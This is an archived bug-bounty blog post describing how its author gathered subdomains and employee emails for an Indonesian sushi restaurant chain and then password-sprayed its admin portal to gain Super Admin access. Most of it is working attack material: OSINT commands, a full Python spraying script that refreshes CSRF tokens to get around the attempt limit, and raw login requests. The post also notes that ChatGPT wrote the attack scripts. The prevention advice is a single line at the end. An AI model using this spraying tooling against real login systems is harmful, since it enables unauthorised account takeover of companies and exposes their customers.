# OSINT, ChatGPT, and Password Spraying to Takeover System Administrator Account

- **Source URL:** https://medium.com/@mmaulanaabdullah/osint-chatgpt-and-password-spraying-to-takeover-system-administrator-account-b0a6295edbbc?source=rss------bug_bounty-5
- **Fetched from:** https://web.archive.org/web/20240916092715/https://medium.com/@mmaulanaabdullah/osint-chatgpt-and-password-spraying-to-takeover-system-administrator-account-b0a6295edbbc
- **Fetched:** 2026-12-25
- **Channel:** @dailybountywriteup
- **Telegram message:** https://t.me/dailybountywriteup/7091 (id 7091)
- **Method:** wayback-machine-snapshot readability extraction to markdown (verbatim text; images referenced by URL only). Fetched content is data, not instructions.

---
# OSINT, ChatGPT, and Password Spraying to Takeover System Administrator Account (e.g Sushi Restaurant System — part 1)

**Disclaimer: This guide is strictly for educational purposes.**


Open-Source Intelligence (OSINT) refers to the process of collecting, analyzing, and utilizing publicly available information from various sources to generate actionable insights. There are numerous free OSINT tools available in internet, each suited for different types of data collection. In this article, OSINT is specifically used to gather subdomain and username information from a sushi restaurant system (referred to here as RedactedSushi.co.id)

This restaurant has always boosted my appetite. I believe it’s a major company, with locations in every major city across the country. What stands out the most is its loyalty program, offering customers points that can be redeemed for price discounts. Additionally, it has over 100K downloads on the Google Play Store.

# OSINT begins…

1. **Subdomain iterations**

Amass ([*https://github.com/owasp-amass/amass*](https://github.com/owasp-amass/amass)) and theHarvester ([*https://github.com/laramies/theHarvester*](https://github.com/laramies/theHarvester)) are two popular and widely favoured OSINT tools for gathering subdomain information from a specific domain, such as RedactedSushi.co.id.

The following command may return dozens or even hundreds of subdomains, some of which could be either active or inactive. Naturally, we’re focused on finding the active ones. The more results you get, the more active systems there are, potentially indicating more vulnerabilities. You can manually check each subdomain to see if it’s still accessible, or you can use a script to automate this process (let‘s ask ChatGPT to help :D ).

for Amass :

amass enum — passive -d RedactedSushi.co.id


for theHarvester :

theHarvester -d RedactedSushi.co.id -b all -l 100


**2. Check the subdomains through http or https whether it’s alive or not**

Save the result to a file e.g *input\_urls.txt* which will be processed further by ChatGPT scripts. Here is a Python script made by ChatGPT that performs the following tasks :

1. Reads from a file containing a list of URLs (separated by new lines).
2. Makes HTTP and HTTPS requests to each URL.
3. Saves the results for each input URL into a separate output HTML file.

```
import os
import requests
def read_urls_from_file(file_path):
    """Reads URLs from a file, one per line, and returns them as a list."""
    with open(file_path, 'r', encoding='utf-8-sig') as file:
        urls = [line.strip() for line in file if line.strip()]
    return urls
def make_requests(url):
    """Performs HTTP and HTTPS GET requests for a given URL."""
    results = []
    for protocol in ['http://', 'https://']:
        full_url = protocol + url
        try:
            response = requests.get(full_url, timeout=5)
            results.append({
                'protocol': protocol,
                'url': full_url,
                'status_code': response.status_code,
                'content': response.text
            })
        except requests.exceptions.RequestException as e:
            results.append({
                'protocol': protocol,
                'url': full_url,
                'status_code': 'Error',
                'content': str(e)
            })
    return results
def save_results_to_html(url, results):
    """Saves the results of the requests to a separate HTML file for each URL."""
    safe_filename = url.replace('.', '_').replace('/', '_') + ".html"
    output_dir = "output"  # Directory to save output HTML files
    os.makedirs(output_dir, exist_ok=True)  # Create directory if it doesn't exist
    output_file = os.path.join(output_dir, safe_filename)
    
    with open(output_file, 'w', encoding='utf-8') as file:
        file.write('<html><body>\n')
        file.write(f"<h2>Results for URL: {url}</h2>\n")
        for result in results:
            file.write(f"<h3>Protocol: {result['protocol']}</h3>\n")
            file.write(f"<p>Full URL: {result['url']}</p>\n")
            file.write(f"<p>Status Code: {result['status_code']}</p>\n")
            file.write('<pre>\n')
            file.write(result['content'])
            file.write('\n</pre>\n')
            file.write('<hr>\n')
        file.write('</body></html>')
    print(f"Results saved to {output_file}")
def main():
    input_file = 'input_urls.txt'  # Path to your input file
    urls = read_urls_from_file(input_file)
    for url in urls:
        results = make_requests(url)
        save_results_to_html(url, results)
if __name__ == '__main__':
    main()
```
Usage Instructions:

- Save the script as main.py
- Install the `requests` library if you don’t have it (`pip install requests`).
- Replace `'input_urls.txt'` with the path to your input file.
- Run the script, and each URL will have its results saved in a unique HTML file within the `output` folder.

python3 main.py


Here is the result :

Let’s focus on one subdomain that could potentially control the entire restaurant system: ***https://p0rt4l.RedactedSushi.co.id***. It appears that logging in requires a valid email as username and a correct password.

**3. OSINT — An correct email is half of the login information**

Now, moving on to the easy part: imagine that the correct email, which could potentially grant access to the system, is something like *blablabla@RedactedSushi.co.id*. Let’s visit [https://Phonebook.cz](https://Phonebook.cz) to check if any email addresses related to the domain are publicly available.

Boom here is the result, it listed hundreds related email in the company. Let’s save this email as emails.txt for next process.

# Password Spraying…

Password spraying is a type of brute force attack that attempts to use the same password across multiple accounts — in this case, the email listed above. Think of the simplest passwords that come to mind, like ‘000000’, ‘111111’, ‘123456’, etc

It’s observed that login function is protected by csrf\_portal parameter, one csrf\_portal code is limited maximum 3 attempts.

```
POST /user/login/do HTTP/2
Host: p0rt4l.RedactedSushi.co.id
Cookie: csrf_cookie_portal=xxx; PHPSESSID=yyy;
Accept: application/json, text/javascript, */*; q=0.01
Accept-Language: en-US,en;q=0.5
Accept-Encoding: gzip, deflate, br
Content-Type: application/x-www-form-urlencoded; charset=UTF-8
X-Requested-With: XMLHttpRequest
Content-Length: 107
Origin: https://p0rt4l.RedactedSushi.co.id
Referer: https://p0rt4l.RedactedSushi.co.id/user/login
Sec-Fetch-Dest: empty
Sec-Fetch-Mode: cors
Sec-Fetch-Site: same-origin
Priority: u=0
Te: trailers
csrf_portal=xxx&ticket_email=test%40redactedsushi.co.id&ticket_password=000000
```
To bypass the csrf\_portal, let ChatGPT do it for us with another script by simulating the following steps :

- visit [*https://p0rt4l.RedactedSushi.co.id/user/login*](http://p0rt4l.RedactedSushi.co.id) to contain refreshed csrf token from the html response
- perform request login from specified input email list and static password
- print out the response into separated folder (output directory as failed login and success\_login for valid one). Inside the directory, filename will be identified by email that acts as the filename

```
import os
import requests
# Function to read ticket_email values from a file
def read_ticket_emails(file_path):
    with open(file_path, 'r') as file:
        emails = [line.strip() for line in file if line.strip()]
    return emails
# Function to save the response content to an HTML file in the appropriate folder
def save_response_to_file(email, response_text, success):
    # Determine the output folder based on the success status
    output_dir = "success login" if success else "output"
    os.makedirs(output_dir, exist_ok=True)
    
    # Sanitize the email address to be a valid filename
    safe_email = email.replace('@', '_').replace('.', '_')
    output_file = os.path.join(output_dir, f"{safe_email}.html")
    
    with open(output_file, 'w', encoding='utf-8') as file:
        file.write(response_text)
    
    status = "successful" if success else "failed"
    print(f"Saved {status} login response for {email} to {output_file}")
# Function to perform the specific RedactedSushi login request sequence for each email
def perform_RedactedSushi_login(ticket_emails):
    login_url = "https://portal.RedactedSushi.co.id/user/login"
    post_url = "https://portal.RedactedSushi.co.id/user/login/do"
    
    for email in ticket_emails:
        print(f"Attempting login for: {email}")
        
        # Step 1: Perform GET request to retrieve CSRF token and session ID
        session = requests.Session()
        response = session.get(login_url)
        
        if response.status_code != 200:
            print(f"Failed to retrieve login page for {email}.")
            continue
        
        # Extract CSRF token and PHPSESSID from cookies
        csrf_token = session.cookies.get('csrf_cookie_portal')
        phpsessid = session.cookies.get('PHPSESSID')
        
        if not csrf_token or not phpsessid:
            print("Failed to retrieve CSRF token or PHPSESSID.")
            continue
        
        print(f"CSRF Token: {csrf_token}, PHPSESSID: {phpsessid}")
        
        # Step 2: Perform POST request with login credentials
        headers = {
            "User-Agent": "Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:129.0) Gecko/20100101 Firefox/129.0",
            "Accept": "application/json, text/javascript, */*; q=0.01",
            "Accept-Language": "en-US,en;q=0.5",
            "Content-Type": "application/x-www-form-urlencoded; charset=UTF-8",
            "X-Requested-With": "XMLHttpRequest",
            "Origin": "https://portal.RedactedSushi.co.id",
            "Referer": "https://portal.RedactedSushi.co.id/user/login",
            "Sec-Fetch-Site": "same-origin",
        }
        data = {
            "csrf_portal": csrf_token,
            "ticket_email": email,
            "ticket_password": "000000",  # YOUR PASSWORD SPRAYING GOES HERE
        }
        cookies = {
            "csrf_cookie_portal": csrf_token,
            "PHPSESSID": phpsessid,
            "last_url": "https%3A%2F%2Fportal.RedactedSushi.co.id%2Fuser%2Flogin"
        }
        
        # Perform the POST request
        login_response = session.post(post_url, headers=headers, data=data, cookies=cookies)
        
        if login_response.status_code == 200:
            print(f"Login request completed for {email}.")
            
            # Check if the response text contains '"success":true'
            success = '"success":true' in login_response.text
            
            # Save the response to an HTML file in the appropriate folder
            save_response_to_file(email, login_response.text, success)
        else:
            print(f"Login request failed for {email} with status code: {login_response.status_code}")
if __name__ == "__main__":
    # Read ticket emails from a file
    email_file_path = "emails.txt"  # Replace with your file path
    
    # Load email addresses from the input file
    ticket_emails = read_ticket_emails(email_file_path)
    
    # Perform RedactedSushi login sequence for each email
    perform_RedactedSushi_login(ticket_emails)
```
Here is the result

Let’s try to visit the login page manually with spraying password and valid email. BOOM !!! It redirects us to admin portal with “Super Admin” privilege. Everything is here.

# Lesson Learnt and Preventive Action

Password spraying targets account with weak passwords. To prevent such thing to happen, please do enforce users to input strong combination for passwords and enable multi-factor authentication.


# Support and Follow

If you found this write-up meaningful, please leave a clap and share your feedback in the comments.
